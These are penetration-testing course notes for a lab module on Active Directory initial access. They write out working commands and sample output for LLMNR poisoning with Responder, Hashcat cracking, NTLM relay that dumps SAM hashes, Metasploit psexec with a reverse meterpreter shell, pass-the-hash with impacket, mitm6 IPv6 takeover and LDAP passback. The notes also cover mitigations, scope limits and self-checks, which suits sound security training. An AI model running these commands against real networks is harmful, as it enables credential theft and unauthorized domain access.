---
id: M06-STUDENT
title: M06 Student Notes
type: student-notes
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre, student]
export: include
last_reviewed: 2026-08-28
tags: [active-directory, initial-access, lab-03, student-notes]
module: M06
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-08-28
---

# M06 Student Notes

## Module Overview

In M06 your bare-metal Kali source system is on the same approved LAB-03 network as the Active Directory environment, but it is not domain joined. You begin without domain credentials. Your job is to determine whether normal network, authentication, service, or device behavior creates an authorized initial route into the domain environment.

Some corporate engagements begin with one low-privilege user account. This course mentions that model for awareness, but the normal M06 practical starts with no domain credential.

>[!danger] Authorized lab only
> Run M06 activity only inside your assigned LAB-03 environment and only when the instructor directs you to begin. Stop immediately if output shows an unexpected network, host, domain, credential, or interface.

## What M06 Is Really About

M06 is not about memorizing tool commands. It is about knowing which condition makes a method possible.

```text
Condition present → Approved method selected → Result interpreted → Evidence preserved → Stop
```

The target outcome is a first foothold or authentication outcome that can be handed to M07. M07 owns post-compromise enumeration. M08 and later modules own broader post-compromise attacks, lateral movement, domain compromise, and post-exploitation.

>[!abstract] Initial-access decision model
> 1. Confirm scope and source system.
> 2. Identify the condition that creates an opportunity.
> 3. Choose the least-disruptive approved method.
> 4. Execute only the directed step.
> 5. Validate the result.
> 6. Record enough evidence.
> 7. Stop or hand off to M07.

## Required Evidence

Maintain one local evidence directory during the module and submit through the repository-approved route after instruction.

For each technique, capture:

- technique name and time;
- source system and interface context;
- approved target or event source;
- prerequisite you validated;
- result category;
- identity and privilege only where shell access is obtained;
- mitigation or failure interpretation;
- raw-output or screenshot reference; and
- whether cleanup or snapshot restoration is required.

Do not spread recovered credentials or captured material into unnecessary files. Preserve only what the instructor requires.

## Technique Map

| Technique family | What it abuses | Normal output | What it is not |
|---|---|---|---|
| LLMNR poisoning | Fallback local name resolution after DNS failure | Captured NTLM challenge-response material | A plaintext password by itself |
| Offline cracking | Weak recoverable password represented in captured material | Recovered lab password | Relay or remote execution |
| SMB relay | Incoming authentication forwarded to an eligible service | Relay result, protected-data output, command proof, or interactive client | Cracking |
| Shell access | Approved credential or authentication material used against remote administration paths | Minimal command shell validation | Permission to enumerate freely |
| IPv6 attack | DHCPv6/DNS influence in a Windows environment | Relay behavior, directory artifact, or directed domain change | Long-running network interception |
| Passback | Device or application credential test redirected to the source system | Exposed service-account authentication behavior | General web exploitation |

## 1. LLMNR Poisoning

LLMNR means **Link-Local Multicast Name Resolution**. It can be used when conventional DNS resolution does not answer a local name-resolution question. NBT-NS is related Windows fallback awareness, but LLMNR is the required practical in this module.

The weakness is not that DNS fails by itself. The weakness is that a victim may ask the local network who owns a name, accept a response from the wrong system, and then attempt authentication to that system.

```mermaid
sequenceDiagram
    participant V as Victim
    participant S as Legitimate Server
    participant H as Authorized Lab Listener

    V->>S: Request access to an incorrect resource name
    S-->>V: Unknown resource
    V-->>H: Local name-resolution request
    H-->>V: Spoofed response for the requested name
    V->>H: Authentication attempt
    Note over V,H: NTLM challenge-response material is exposed
```

>[!warning] Common misconception
> Captured NetNTLMv2-style challenge-response material is not the same thing as a reusable plaintext password and is not the same thing as a stored NT hash.

### Capturing hashes with Responder

First review the approved help or option view:

```bash
responder -h
```

The instructor will identify only the options needed for the LAB-03 workflow: the approved interface, the approved listener behavior, output location, and any options that must remain disabled.

Then run the approved capture workflow:

```bash
sudo responder -I <interface> -dP
```

- `-d` - Enable DHCPv4 poisoning. Injects WPAD in DHCP
- `-P` - Force proxy authentication. Highly effective. (can't  use with -w)

Responder answers selected local name-resolution traffic in the approved lab. A file share path is only one trigger. The key point is that the lab victim generates a name-resolution and authentication event at the instructor’s direction.

Expected output category:

```text
<SNIP>
[SMB] NTLMv2-SSP Client   : <source-ip>
[SMB] NTLMv2-SSP Username : <domain\user>
[SMB] NTLMv2-SSP Hash     : <user>::<domain>:<NetNTLMv2-HASH>
<SNIP>
```

Record:

- source interface;
- triggering event;
- user or host context shown in output;
- captured-material type;
- output location;
- time.

### Cracking captured hashes
Save captured hash in original form into a file.

After capture, the lab password is deliberately recoverable. You must use the correct hash type and input format. The instructor will show how to confirm the relevant Hashcat example category. For this module, NTLMv2 challenge-response material maps to Hashcat mode `5600`.

```bash
hashcat -m 5600 <hash-file> <wordlist> -O
```

The `-m` option selects the Hashcat mode. In this exercise, failure to recover the password usually means that the input, mode, material, or wordlist is wrong. Ask for remediation rather than guessing new syntax.

Expected output category:

```text
<SNIP>
<user>::<domain>:<NetNTLMv2-HASH>:<cracked-password>
<SNIP>
```

>[!tip] Evidence habit
> Your evidence should prove the chain: authorized capture event → correct material classification → bounded cracking attempt → recovered lab password → interpretation.

### LLMNR Poisoning Mitigation

The strongest mitigation is to remove the fallback condition where feasible:

- disable LLMNR;
- disable NBT-NS where feasible;
- maintain reliable DNS hygiene so users and systems do not depend on fallback behavior;
- require strong passwords so captured challenge-response material is less likely to crack;
- use network segmentation and monitoring; and
- use Network Access Control where the organization requires stronger connection controls.

>[!question]- Check yourself
> - What exact condition made LLMNR poisoning possible?
> - Did you capture a plaintext password, a stored NT hash, or challenge-response material?
> - Why can cracking fail in real environments even when capture succeeds?

## 2. SMB Relay Attacks

Instead of cracking captured material, an attacker in an authorized lab may relay an incoming authentication attempt to another eligible system. Capture and relay are different outcomes.

### Requirements

SMB relay depends on several conditions:

- an incoming authentication attempt must occur;
- the relay destination must be approved and reachable;
- the destination must not require protections that invalidate the selected relay path;
- the relayed identity must have the rights needed for the selected result;
- the source and relay target must be distinct in the lab scenario; and
- the workflow must remain inside LAB-03.

Do not memorize operating-system defaults. Validate the actual LAB-03 target state the instructor gives you.

### Identify host

Use the approved target-identification:

```bash
nmap -Pn -p445 --script smb2-security-mode <subnet-cider>
```

The instructor will explain why the approved scan checks the intended service condition and why `-Pn` may be useful when the exercise is focused on service state rather than host discovery.

Save targets into a `targets.txt` file - you need two targets with smb signing not required in order to relay.

Document target eligibility before executing relay.

### SMB Relay

For relay, Responder must not consume the same authentication path that the relay tool needs. In the lab, the instructor will direct the Responder configuration state.

Reference configuration state of `/etc/responder/Responder.conf`:

```text
SMB      = Off
HTTP     = Off
DCERPC   = Off
WINRM    = Off
LDAP     = Off
SQL      = Off
```

Run the approved Responder workflow:

```bash
sudo responder -I <interface> -dP
```

Run the approved relay workflow:

```bash
sudo impacket-ntlmrelayx -tf targets.txt -smb2support
```

The target file contains the approved relay target or targets. The instructor will trigger the authentication event. In LAB-03, this may involve a directed sign-in or reboot event on the assigned workstation.

Expected output category:

```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Protocol Client SMB loaded..
[*] Protocol Client DCSYNC loaded..
[*] Protocol Client MSSQL loaded..
[*] Protocol Client SMTP loaded..
[*] Protocol Client RPC loaded..
[*] Protocol Client HTTPS loaded..
[*] Protocol Client HTTP loaded..
[*] Protocol Client LDAPS loaded..
[*] Protocol Client LDAP loaded..
[*] Protocol Client IMAPS loaded..
[*] Protocol Client IMAP loaded..
[*] Protocol Client WINRMS loaded..

[*] Running in relay mode to hosts in targetfile

[*] Setting up SMB Server on port 445
[*] Setting up HTTP Server on port 80
[*] Setting up WCF Server on port 9389
[*] Setting up WinRM (HTTP) Server on port 5985
[*] Setting up RAW Server on port 6666
[*] Setting up WinRMS (HTTPS) Server on port 5986
[*] Setting up RPC Server on port 135

[*] Multirelay enabled

[*] Servers started, waiting for connections

[*] (SMB): Received connection from <DOMAIN>/<USER> at <NETBIOS_NAME>, connection will be relayed after re-authentication

[*] (SMB): Connection from <DOMAIN>/<USER>@<SOURCE_IP> controlled, attacking target smb://<TARGET_IP>

[-] (SMB): Authenticating against smb://<TARGET_IP> as <DOMAIN>/<USER> FAILED

[*] (SMB): Received connection from <DOMAIN>/<USER> at <NETBIOS_NAME>, connection will be relayed after re-authentication

[*] (SMB): Connection from <DOMAIN>/<USER>@<SOURCE_IP> controlled, attacking target smb://<TARGET_IP>

[*] (SMB): Authenticating connection from <DOMAIN>/<USER>@<SOURCE_IP> against smb://<TARGET_IP> SUCCEED [1]

[*] All targets processed!

[*] (SMB): Connection from <DOMAIN>/<USER>@<SOURCE_IP> controlled, but there are no more targets left!

[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Service RemoteRegistry is in stopped state
[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Service RemoteRegistry is disabled, enabling it
[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Starting service RemoteRegistry

[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Target system bootKey: <BOOT_KEY>

[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Dumping local SAM hashes (uid:rid:lmhash:nthash)

Administrator:500:<LM_HASH>:<NTLM_HASH>:::
Guest:501:<LM_HASH>:<NTLM_HASH>:::
DefaultAccount:503:<LM_HASH>:<NTLM_HASH>:::
WDAGUtilityAccount:504:<LM_HASH>:<NTLM_HASH>:::
<LOCAL_USER>:1001:<LM_HASH>:<NTLM_HASH>:::

[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Done dumping SAM hashes for host: <TARGET_IP>

[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Stopping service RemoteRegistry

[*] smb://<DOMAIN>/<USER>@<TARGET_IP> [1] -> Restoring the disabled state for service RemoteRegistry
```

Record whether the relay produced protected-data output, a command-execution proof, an interactive-client option, or a failure that can be explained by target eligibility.

### Interactive mode with shell

Where time and lab state permit, the instructor may show or direct the interactive client option:

```bash
sudo impacket-ntlmrelayx -tf target.txt -smb2support -i
```

Expected interactive marker:

```text
[*] smb://<domain>/<user>@<ip> [1] -> Started interactive SMB client shell via TCP on 127.0.0.1:11000
```

Bind to the approved connection only when directed:

```text
nc 127.0.0.1 11000
```

Expected output category:

```text
Type help for list of commands
# help

 open {host,port=445} - opens a SMB connection against the target host/port
 reconnect - reconnect connection, useful for broken pipes & interrupted sessions
 login {domain/username,passwd} - logs into the current SMB connection, no parameters for NULL connection. If no password specified, it'll be prompted
 kerberos_login {domain/username,passwd} - logs into the current SMB connection using Kerberos. If no password specified, it'll be prompted. Use the DNS resolvable domain name
 login_hash {domain/username,lmhash:nthash} - logs into the current SMB connection using the password hashes
 logoff - logs off
 shares - list available shares
 use {sharename} - connect to an specific share
 cd {path} - changes the current directory to {path}
 lcd {path} - changes the current local directory to {path}
 pwd - shows current remote directory
 password - changes the user password, the new password will be prompted for input
 ls {wildcard} - lists all the files in the current directory
 lls {dirname} - lists all the files on the local filesystem.
 tree {filepath} - recursively lists all files in folder and sub folders
 rm {file} - removes the selected file
 mkdir {dirname} - creates the directory under the current path
 rmdir {dirname} - removes the directory under the current path
 put {filename} - uploads the filename into the current path
 get {filename} - downloads the filename from the current path
 mget {mask} - downloads all files from the current directory matching the provided mask
 cat {filename} - reads the filename from the current path
 mount {target,path} - creates a mount point from {path} to {target} (admin required)
 umount {path} - removes the mount point at {path} without deleting the directory (admin required)
 list_snapshots {path} - lists the vss snapshots for the specified path
 info - returns NetrServerInfo main results
 who - returns the sessions currently connected at the target host (admin required)
 close - closes the current SMB Session
 exit - terminates the server process (and this session)
```

### Execute command on machine

As a bounded proof of concept, the instructor may direct a small command-execution result:

```bash
sudo impacket-ntlmrelayx -tf target.txt -smb2support -c whoami
```

Expected output category:

```bash
[*] smb://<domain>/<user>@<ip> [1] -> Executed specified command on host: <ip>
nt authority\system
```

>[!warning] Relay does not mean cracking
> Relay uses an authentication attempt against another eligible service. It does not recover the user’s plaintext password.

Restore configuration in `/etc/responder/Responder.conf` after relay execution:

```text
SMB      = On
HTTP     = On
DCERPC   = On
WINRM    = On
LDAP     = On
SQL      = On
```
### SMB Relay Attack Defenses

Defensive controls include:

- require SMB signing where relay would otherwise be possible;
- reduce or remove NTLM use where operationally feasible;
- implement account tiering so privileged identities do not log on broadly;
- restrict local administrator rights;
- monitor unusual authentication paths and administrative service activity; and
- validate current host policy instead of relying on assumptions about defaults.

## 3. Gaining Shell Access

Shell access in M06 means a first, controlled foothold. It does not authorize post-compromise enumeration. When you get a shell, validate identity and stop.

### Metasploit, with a password

```bash
msfconsole

msf > use exploit/windows/smb/psexec
msf exploit(windows/smb/psexec) > set payload windows/x64/meterpreter/reverse_tcp
msf exploit(windows/smb/psexec) > set RHOSTS <target-ip>
msf exploit(windows/smb/psexec) > set smbdomain <domain>
msf exploit(windows/smb/psexec) > set smbuser <user>
msf exploit(windows/smb/psexec) > set smbpass <password>
msf exploit(windows/smb/psexec) > set LHOST <attacker-ip>

run
```

Use only the password recovered or assigned through the instructor-approved lab flow.

### Metasploit, with a hash

Hashes may be represented differently depending on the tool and protocol. The instructor will explain the expected form for LAB-03. Example below uses local account and hash.

```bash
msf exploit(windows/smb/psexec) > set smbuser <local-user>
msf exploit(windows/smb/psexec) > unset smbdomain
set smbpass <LM_HASH>:<NTLM_HASH>

run
```

In LAB-03, the local administrator password reuse condition supports this teaching example. Treat it as a lab condition, not a universal rule.

>[!note]
> Metasploit sessions can be backgrounded and revisited. This is useful for delivery, but it does not expand the M06 scope.

```bash
msf exploit(windows/smb/psexec) > run

[*] Started reverse TCP handler on <ATTACKER_IP>:4444

[*] <TARGET_IP>:445 - Connecting to the server...

[*] <TARGET_IP>:445 - Authenticating to <TARGET_IP>:445 as user '<USERNAME>'...

[*] <TARGET_IP>:445 - Selecting PowerShell target

[*] <TARGET_IP>:445 - Executing the payload...

[+] <TARGET_IP>:445 - Service start timed out, OK if running a command or non-service executable...

[*] Sending stage (255674 bytes) to <TARGET_IP>

[*] Meterpreter session 4 opened (<ATTACKER_IP>:4444 -> <TARGET_IP>:52343) at <TIMESTAMP>

meterpreter > background

[*] Backgrounding session 4...

msf exploit(windows/smb/psexec) > sessions

Active sessions
===============

  Id  Name  Type                     Information                                 Connection
  --  ----  ----                     -----------                                 ----------
   2         meterpreter x64/windows                                          <ATTACKER_IP>:4444 -> <TARGET_IP>:52338 (<TARGET_IP>)
   3         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ <NETBIOS_NAME>     <ATTACKER_IP>:4444 -> <TARGET_IP>:52340 (<TARGET_IP>)
   4         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ <NETBIOS_NAME>     <ATTACKER_IP>:4444 -> <TARGET_IP>:52343 (<TARGET_IP>)

msf exploit(windows/smb/psexec) > sessions 4

[*] Starting interaction with 4...

meterpreter >
```

### PsExec

PsExec-style execution is another way to request remote execution when the target, network path, authentication material, and permissions support it.

With a password:

```bash
impacket-psexec <domain>/<user>:<password>@<target-ip>
```

With a hash:

```bash
impacket-psexec <domain>/<user>@<target-ip> -hashes <hash>
```

>[!info] PsExec, WMIExec, SMBExec, and Evil-WinRM
> These are not interchangeable labels for the same thing. Method choice depends on the service path, host firewall, authentication form, account rights, endpoint controls, and the evidence you need. Evil-WinRM requires a suitable WinRM path and authorization. WMIExec and SMBExec are fallback concepts for later decision-making, not M06 practical branches.

### Shell stop point

For M06, run only the instructor-approved identity check. The expected proof is enough to answer:

- Which account context is active?
- Which host answered?
- Does the context match the expected level for the exercise?

Then stop. Do not browse files, collect credentials, enumerate shares, dump data, establish persistence, or move laterally.

>[!danger] Stop after foothold validation
> A shell is not permission to continue exploring. M07 owns enumeration after initial access.

## 4. IPv6 Attacks

Many Windows environments use IPv4 operationally while IPv6 remains enabled. The lab demonstrates how IPv6 behavior can influence name resolution and authentication flow.

mitm6 is used in LAB-03 to demonstrate an IPv6 DNS takeover concept through DHCPv6/DNS influence. This can support authentication relay and produce bounded directory artifacts or an instructor-directed domain-modification result.

>[!danger] Time-boxed disruptive activity
> IPv6 interception can cause outages. Run it only when the instructor starts the window. Stop immediately when directed. Do not leave it running.

### IPv6 DNS takeover via mitm6

Set the approved relay workflow:

```bash
sudo impacket-ntlmrelayx -6 -t ldaps://<dc-ip> -wh fakewpad.<domain> -l lootme
```

In a second terminal, run the approved mitm6 workflow:

```bash
sudo mitm6 -d <domain> -i <interface>
```

The instructor will direct the event, such as a workstation reboot or sign-in action. Record start time, stop time, and the exact output category.

Check the approved artifact location:

```text
ls lootme
domain_computers_by_os.html  domain_computers.json  domain_groups.json  domain_policy.json  domain_trusts.json          domain_users.html
domain_computers.grep        domain_groups.grep     domain_policy.grep  domain_trusts.grep  domain_users_by_group.html  domain_users.json
domain_computers.html        domain_groups.html     domain_policy.html  domain_trusts.html  domain_users.grep
```

Do not analyze directory output in M06. M07 owns directory and post-compromise enumeration.

### IPv6 Attack Defenses

Mitigations include:

- block or control DHCPv6 and router-advertisement behavior where not authorized;
- control WPAD if it is not used internally;
- enforce LDAP signing and channel binding where applicable;
- reduce NTLM relay exposure;
- use Protected Users or sensitive-account settings where appropriate for privileged accounts;
- monitor unexpected DHCPv6, DNS, and relay behavior; and
- understand that disabling IPv6 entirely is possible but usually not the best default in Windows environments because it can have side effects.

## 5. Passback Attacks

Passback attacks target applications or devices that store credentials for another service. The LAB-03 example uses a printer simulation.

The printer is a Debian Samba/Winbind domain-member server with a Flask web interface:

```text
10.10.10.50:8080
```

The relevant service identity is `svc_printer`. The lab intentionally uses unencrypted LDAP simple-bind behavior for this exercise.

The concept:

```text
Device stores LDAP settings → Student changes LDAP destination as instructed
→ Device tests bind → Controlled listener receives authentication behavior
→ Student records result and mitigation
```

Run the approved listener:

```bash
sudo responder -I <interface> -dP
```

Use the printer web interface only as directed. Change only the approved LDAP destination field. Then trigger the approved test bind.

Expected output category:

```text
[+] Listening for events...
[LDAP] Cleartext Client   : <source-ip>
[LDAP] Cleartext Username : <username>@<domain>
[LDAP] Cleartext Password : <cleartext-password>
```

>[!warning] Passback boundary
> This is not a general web-application test. Do not browse unrelated settings, attempt default credentials outside the assigned workflow, or modify other device state.

### Passback mitigations

- avoid storing privileged credentials in device or application settings;
- use least-privilege service accounts;
- protect administrative interfaces;
- avoid cleartext bind behavior;
- validate destination changes and configuration access;
- monitor unexpected bind destinations;
- rotate service-account credentials after exposure; and
- review printer and IoT-style devices during internal security assessments.

## 6. Initial Attack Strategy

Keep the teaching sequence in this module, but select techniques in real work by prerequisites and risk.

| If you observe... | Consider... | Stop if... |
|---|---|---|
| Failed local name resolution and LLMNR enabled | LLMNR poisoning | the source, interface, or victim is outside scope |
| Incoming authentication and relay-eligible target | SMB relay | signing, rights, or target eligibility does not support the outcome |
| Recovered credential or approved hash material | Controlled shell access | identity validation is complete |
| Windows IPv6 behavior and approved time window | mitm6 workflow | the window ends or unintended systems appear |
| Device with LDAP or service-account configuration | Passback | the setting or device is not assigned |

A defensible method is the least-disruptive approved method that can answer the mission question with enough evidence.

>[!success] M06 readiness
> You are ready for M07 when you can explain what gave you the foothold or authentication result, show evidence for it, identify the active account or output category, and state what enumeration question M07 should answer next.

## Summary

- LLMNR poisoning captures authentication material from fallback name resolution.
- Cracking attempts to recover the plaintext password offline.
- SMB relay uses an authentication attempt against another eligible service.
- Shell access uses approved credential or authentication material and stops after identity validation.
- IPv6 attacks abuse Windows IPv6/DNS behavior and must be time-boxed.
- Passback abuses device or application credential testing.
- M06 ends with evidence and a handoff, not post-compromise exploration.

## Self-Check

1. What is the difference between capture, cracking, relay, and shell access?
2. Why does SMB signing affect relay eligibility?
3. What evidence proves that a shell belongs to the expected identity and host?
4. Why is mitm6 time-boxed?
5. Why is disabling IPv6 not the preferred default mitigation?
6. What does M07 own that M06 does not?
